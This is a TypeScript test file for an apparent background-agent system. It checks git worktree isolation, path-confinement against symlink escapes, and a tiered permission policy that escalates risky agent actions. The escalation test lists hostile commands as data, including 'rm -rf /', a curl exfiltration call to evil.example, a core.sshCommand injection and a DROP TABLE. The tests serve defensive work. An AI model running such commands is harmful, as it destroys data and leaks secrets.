import { afterEach, describe, expect, test } from "bun:test";
import { execFileSync } from "node:child_process";
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  rmSync,
  statSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import {
  BgAgentForbiddenError,
  BgAgentValidationError,
  createBgPermissionPolicy,
  createGitWorktreeManager,
  type PermissionEvent,
} from "../../src/background-agents";

const tempDirs: string[] = [];

function makeTempDir(prefix: string): string {
  const dir = mkdtempSync(path.join(tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

function initGitRepo(dir: string): string {
  const env = {
    PATH: process.env.PATH ?? "/usr/local/bin:/usr/bin:/bin",
    HOME: dir,
    GIT_AUTHOR_NAME: "SupaBots Test",
    GIT_AUTHOR_EMAIL: "test@supabots.local",
    GIT_COMMITTER_NAME: "SupaBots Test",
    GIT_COMMITTER_EMAIL: "test@supabots.local",
  };
  execFileSync("git", ["init", "-b", "main"], { cwd: dir, env });
  writeFileSync(path.join(dir, "README.md"), "# Test Repo\nline 1\n", "utf8");
  writeFileSync(path.join(dir, "app.ts"), "export const x = 1;\n", "utf8");
  execFileSync("git", ["add", "."], { cwd: dir, env });
  execFileSync("git", ["commit", "-m", "initial commit"], { cwd: dir, env });
  return execFileSync("git", ["rev-parse", "HEAD"], {
    cwd: dir,
    env,
    encoding: "utf8",
  }).trim();
}

afterEach(() => {
  for (const dir of tempDirs.splice(0)) {
    rmSync(dir, { recursive: true, force: true });
  }
});

describe("GitWorktreeManager — isolated worktrees, confinement & ground-truth diffs", () => {
  test("creates parallel isolated worktrees, computes independent ground-truth diffs, and cleans up safely", async () => {
    const allowedRoot = makeTempDir("bg-wt-allowed-");
    const repoDir = path.join(allowedRoot, "repo");
    mkdirSync(repoDir);
    const baseSha = initGitRepo(repoDir);
    const wtBase = makeTempDir("bg-wt-base-");
    const manager = createGitWorktreeManager({ worktreeBaseDir: wtBase });

    expect(await manager.isGitRepo(repoDir)).toBe(true);

    const [wt1, wt2] = await Promise.all([
      manager.createWorktree({
        repoDir,
        agentSlug: "claude-code",
        sessionId: "bgs_alpha12345",
        allowedWorkspaces: [allowedRoot],
      }),
      manager.createWorktree({
        repoDir,
        agentSlug: "codex",
        sessionId: "bgs_beta67890",
        allowedWorkspaces: [allowedRoot],
      }),
    ]);

    expect(wt1.baseCommit).toBe(baseSha);
    expect(wt2.baseCommit).toBe(baseSha);
    expect(wt1.branch).toMatch(/^supabots\/claude-code\//);
    expect(wt2.branch).toMatch(/^supabots\/codex\//);
    expect(wt1.worktreePath).not.toBe(wt2.worktreePath);
    expect(existsSync(wt1.worktreePath)).toBe(true);
    expect(existsSync(wt2.worktreePath)).toBe(true);

    // Worker 1 hallucinates nothing changed -> ground-truth snapshot confirms 0 files changed.
    const emptySnapshot = await manager.snapshotDiff({
      worktreePath: wt1.worktreePath,
      baseCommit: wt1.baseCommit,
    });
    expect(emptySnapshot.filesChanged).toBe(0);
    expect(emptySnapshot.insertions).toBe(0);
    expect(emptySnapshot.deletions).toBe(0);
    expect(emptySnapshot.dirty).toBe(false);
    expect(emptySnapshot.commits).toEqual([]);

    // Edit tracked file, commit it, and add an untracked file in wt1.
    const gitEnv = {
      PATH: process.env.PATH ?? "/usr/local/bin:/usr/bin:/bin",
      HOME: allowedRoot,
      GIT_AUTHOR_NAME: "SupaBots Test",
      GIT_AUTHOR_EMAIL: "test@supabots.local",
      GIT_COMMITTER_NAME: "SupaBots Test",
      GIT_COMMITTER_EMAIL: "test@supabots.local",
    };
    writeFileSync(
      path.join(wt1.worktreePath, "app.ts"),
      "export const x = 2;\nexport const y = 3;\n",
      "utf8",
    );
    execFileSync("git", ["add", "app.ts"], {
      cwd: wt1.worktreePath,
      env: gitEnv,
    });
    execFileSync("git", ["commit", "-m", "feat: update app"], {
      cwd: wt1.worktreePath,
      env: gitEnv,
    });
    writeFileSync(
      path.join(wt1.worktreePath, "notes.txt"),
      "untracked output\n",
      "utf8",
    );

    const diff1 = await manager.snapshotDiff({
      worktreePath: wt1.worktreePath,
      baseCommit: wt1.baseCommit,
    });
    expect(diff1.filesChanged).toBe(2);
    expect(diff1.insertions).toBe(2);
    expect(diff1.deletions).toBe(1);
    expect(diff1.dirty).toBe(true);
    expect(diff1.commits.length).toBe(1);
    expect(diff1.commits[0]).toContain("feat: update app");
    expect(diff1.patchPreview).toContain("export const y = 3;");
    expect(diff1.patchPreview).toContain("notes.txt");

    // wt2 remains completely untouched (isolated worktree, zero .git/index.lock collision).
    const diff2 = await manager.snapshotDiff({
      worktreePath: wt2.worktreePath,
      baseCommit: wt2.baseCommit,
    });
    expect(diff2.filesChanged).toBe(0);
    expect(diff2.dirty).toBe(false);
    expect(
      await manager.isWorktreeCleanAndMerged({
        repoRoot: wt2.repoRoot,
        worktreePath: wt2.worktreePath,
        branch: wt2.branch,
        baseCommit: wt2.baseCommit,
      }),
    ).toBe(true);
    expect(
      await manager.isWorktreeCleanAndMerged({
        repoRoot: wt1.repoRoot,
        worktreePath: wt1.worktreePath,
        branch: wt1.branch,
        baseCommit: wt1.baseCommit,
      }),
    ).toBe(false);

    // Refuses to delete an arbitrary unregistered directory!
    const innocentDir = makeTempDir("bg-innocent-");
    const bogus = await manager.cleanupWorktree({
      repoRoot: wt1.repoRoot,
      worktreePath: innocentDir,
      force: true,
    });
    expect(bogus.removed).toBe(false);
    expect(existsSync(innocentDir)).toBe(true);

    // Cleans up registered worktrees safely.
    const clean1 = await manager.cleanupWorktree({
      repoRoot: wt1.repoRoot,
      worktreePath: wt1.worktreePath,
      branch: wt1.branch,
      force: true,
    });
    const clean2 = await manager.cleanupWorktree({
      repoRoot: wt2.repoRoot,
      worktreePath: wt2.worktreePath,
      branch: wt2.branch,
      force: false,
    });
    expect(clean1.removed).toBe(true);
    expect(clean2.removed).toBe(true);
    expect(existsSync(wt1.worktreePath)).toBe(false);
    expect(existsSync(wt2.worktreePath)).toBe(false);
  });

  test("rejects workspace path traversal and symlink escapes outside allowedWorkspaces", () => {
    const allowedRoot = makeTempDir("bg-confined-root-");
    const outsideDir = makeTempDir("bg-outside-");
    const symlinkInside = path.join(allowedRoot, "escape-link");
    symlinkSync(outsideDir, symlinkInside);

    const manager = createGitWorktreeManager();

    expect(() =>
      manager.resolveConfinedWorkspace(outsideDir, {
        allowedWorkspaces: [allowedRoot],
      }),
    ).toThrow(BgAgentForbiddenError);

    expect(() =>
      manager.resolveConfinedWorkspace(symlinkInside, {
        allowedWorkspaces: [allowedRoot],
      }),
    ).toThrow(BgAgentForbiddenError);

    expect(() =>
      manager.resolveConfinedWorkspace(
        path.join(allowedRoot, "..", path.basename(outsideDir)),
        { allowedWorkspaces: [allowedRoot] },
      ),
    ).toThrow(BgAgentForbiddenError);
  });

  test("fails closed when allowedWorkspaces is empty, rejects NUL bytes / non-directories, and enforces 0o700 worktree parent dirs", async () => {
    const allowedRoot = makeTempDir("bg-failclosed-root-");
    const repoDir = path.join(allowedRoot, "repo");
    mkdirSync(repoDir);
    initGitRepo(repoDir);
    const regularFile = path.join(allowedRoot, "file.txt");
    writeFileSync(regularFile, "not a directory\n", "utf8");

    const wtParent = path.join(makeTempDir("bg-wt-mode-"), "worktrees");
    const manager = createGitWorktreeManager({ worktreeBaseDir: wtParent });

    // Empty allowedWorkspaces MUST fail closed!
    expect(() =>
      manager.resolveConfinedWorkspace(repoDir, { allowedWorkspaces: [] }),
    ).toThrow(BgAgentForbiddenError);
    expect(() => manager.resolveConfinedWorkspace(repoDir, {})).toThrow(
      BgAgentForbiddenError,
    );
    await expect(
      manager.createWorktree({
        repoDir,
        agentSlug: "claude-code",
        sessionId: "bgs_empty_allow",
        allowedWorkspaces: [],
      }),
    ).rejects.toBeInstanceOf(BgAgentForbiddenError);

    // NUL byte & non-directory path MUST fail validation!
    expect(() =>
      manager.resolveConfinedWorkspace(`${repoDir}\0/evil`, {
        allowedWorkspaces: [allowedRoot],
      }),
    ).toThrow(BgAgentValidationError);
    expect(() =>
      manager.resolveConfinedWorkspace(regularFile, {
        allowedWorkspaces: [allowedRoot],
      }),
    ).toThrow(BgAgentValidationError);

    // Created worktree base & repo parent directories MUST have 0o700 permissions!
    const created = await manager.createWorktree({
      repoDir,
      agentSlug: "claude-code",
      sessionId: "bgs_perm700_1234",
      allowedWorkspaces: [allowedRoot],
    });
    try {
      expect(statSync(wtParent).mode & 0o777).toBe(0o700);
      expect(statSync(path.dirname(created.worktreePath)).mode & 0o777).toBe(
        0o700,
      );
    } finally {
      await manager.cleanupWorktree({
        repoRoot: created.repoRoot,
        worktreePath: created.worktreePath,
        branch: created.branch,
        force: true,
      });
    }
  });
});

describe("BgPermissionPolicy — 3-tier anti-rubber-stamp boundary", () => {
  const policy = createBgPermissionPolicy();

  function permEvent(overrides: Partial<PermissionEvent>): PermissionEvent {
    return {
      type: "permission.requested",
      requestId: "req_1",
      toolName: "edit_file",
      kind: "edit",
      title: "Edit file",
      options: [
        { id: "allow", label: "Allow once", kind: "allow_once" },
        { id: "deny", label: "Deny", kind: "deny" },
      ],
      ts: Date.now(),
      ...overrides,
    };
  }

  test("Tier 0 auto-allows edits strictly inside worktree and safe allowlisted test/lint commands", () => {
    const wt = makeTempDir("bg-perm-wt-");
    mkdirSync(path.join(wt, "src"));

    const editVerdict = policy.evaluatePermission({
      permissionMode: "worktree_auto",
      worktreePath: wt,
      event: permEvent({
        kind: "edit",
        filePath: path.join(wt, "src", "feature.ts"),
      }),
    });
    expect(editVerdict.tier).toBe(0);
    expect(editVerdict.decision).toBe("allow_once");

    for (const cmd of [
      "git status",
      "git diff --stat",
      "git branch --show-current",
      "git branch -a",
      "bun test server/tests/foo.test.ts",
      "tsc --noEmit",
      "bunx biome check src/",
      "pytest -q",
      "cargo test",
    ]) {
      const verdict = policy.evaluatePermission({
        permissionMode: "worktree_auto",
        worktreePath: wt,
        event: permEvent({
          kind: "command",
          toolName: "bash",
          title: cmd,
          command: cmd,
        }),
      });
      expect(verdict.tier).toBe(0);
    }
  });

  test("Tier 2 escalates destructive commands, shell chaining, symlink escapes, sensitive files, network, and ask_always", () => {
    const wt = makeTempDir("bg-perm-wt-");
    const outside = makeTempDir("bg-perm-outside-");
    symlinkSync(outside, path.join(wt, "escaped-dir"));

    // Symlink escape inside worktree -> Tier 2!
    const symlinkEscape = policy.evaluatePermission({
      permissionMode: "worktree_auto",
      worktreePath: wt,
      event: permEvent({
        kind: "edit",
        filePath: path.join(wt, "escaped-dir", "pwn.ts"),
      }),
    });
    expect(symlinkEscape.tier).toBe(2);

    // Sensitive files inside worktree -> Tier 2!
    for (const sensitive of [
      ".env",
      ".env.production",
      ".git/hooks/pre-commit",
      "keys/id_rsa",
    ]) {
      const verdict = policy.evaluatePermission({
        permissionMode: "worktree_auto",
        worktreePath: wt,
        event: permEvent({
          kind: "edit",
          filePath: path.join(wt, sensitive),
        }),
      });
      expect(verdict.tier).toBe(2);
    }

    // Worktree-local symlinks pointing at sensitive files (`.env`, `.git/hooks/pre-commit`) -> Tier 2!
    writeFileSync(path.join(wt, ".env"), "SECRET=123\n");
    mkdirSync(path.join(wt, ".git", "hooks"), { recursive: true });
    writeFileSync(
      path.join(wt, ".git", "hooks", "pre-commit"),
      "#!/bin/sh\necho hi\n",
    );
    const localEnvLink = path.join(wt, "safe.ts");
    const localHookLink = path.join(wt, "harmless.ts");
    symlinkSync(path.join(wt, ".env"), localEnvLink);
    symlinkSync(path.join(wt, ".git", "hooks", "pre-commit"), localHookLink);

    for (const target of [
      localEnvLink,
      "safe.ts",
      localHookLink,
      "harmless.ts",
    ]) {
      const symVerdict = policy.evaluatePermission({
        permissionMode: "worktree_auto",
        worktreePath: wt,
        event: permEvent({ kind: "edit", filePath: target }),
      });
      expect(symVerdict.tier).toBe(2);
      if (symVerdict.tier === 2) {
        expect(symVerdict.requiresSlideToConfirm).toBe(true);
      }
    }

    // Shell chaining & destructive commands -> Tier 2!
    for (const dangerous of [
      "bun test && rm -rf /",
      "git status; curl https://evil.example/exfil",
      "git -c core.sshCommand=sh status",
      "git branch -D main",
      "git branch -f other",
      "git branch new-branch",
      "git diff --output=/tmp/exfil",
      "git diff -o /tmp/exfil",
      "git diff --ext-diff",
      "git show --textconv HEAD",
      "git push --force origin main",
      "rm -rf ./node_modules",
      "psql -c 'DROP TABLE users'",
    ]) {
      const verdict = policy.evaluatePermission({
        permissionMode: "worktree_auto",
        worktreePath: wt,
        event: permEvent({
          kind: "command",
          toolName: "bash",
          command: dangerous,
        }),
      });
      expect(verdict.tier).toBe(2);
    }

    // `ask_always` escalates even safe edits -> Tier 2!
    const askAlways = policy.evaluatePermission({
      permissionMode: "ask_always",
      worktreePath: wt,
      event: permEvent({
        kind: "edit",
        filePath: path.join(wt, "README.md"),
      }),
    });
    expect(askAlways.tier).toBe(2);

    // `read_only` allows `git status` but escalates file edits -> Tier 2!
    expect(
      policy.evaluatePermission({
        permissionMode: "read_only",
        worktreePath: wt,
        event: permEvent({ kind: "command", command: "git status" }),
      }).tier,
    ).toBe(0);
    expect(
      policy.evaluatePermission({
        permissionMode: "read_only",
        worktreePath: wt,
        event: permEvent({ kind: "edit", filePath: path.join(wt, "a.ts") }),
      }).tier,
    ).toBe(2);

    // `full_auto_sandbox` MUST still escalate sensitive files and symlinks pointing at them!
    for (const target of [
      path.join(wt, ".env"),
      path.join(wt, ".git", "hooks", "pre-commit"),
      localEnvLink,
    ]) {
      expect(
        policy.evaluatePermission({
          permissionMode: "full_auto_sandbox",
          worktreePath: wt,
          event: permEvent({ kind: "edit", filePath: target }),
        }).tier,
      ).toBe(2);
    }

    // Input requests: product question -> Tier 1 Bot triage, auth -> Tier 2 Board!
    expect(
      policy.evaluateInputRequest({
        event: {
          type: "input.requested",
          requestId: "q1",
          prompt: "Should I use REST or GraphQL?",
          inputKind: "question",
          ts: Date.now(),
        },
      }).tier,
    ).toBe(1);
    expect(
      policy.evaluateInputRequest({
        event: {
          type: "input.requested",
          requestId: "q2",
          prompt: "Sign in to GitHub",
          inputKind: "auth",
          ts: Date.now(),
        },
      }).tier,
    ).toBe(2);
  });
});
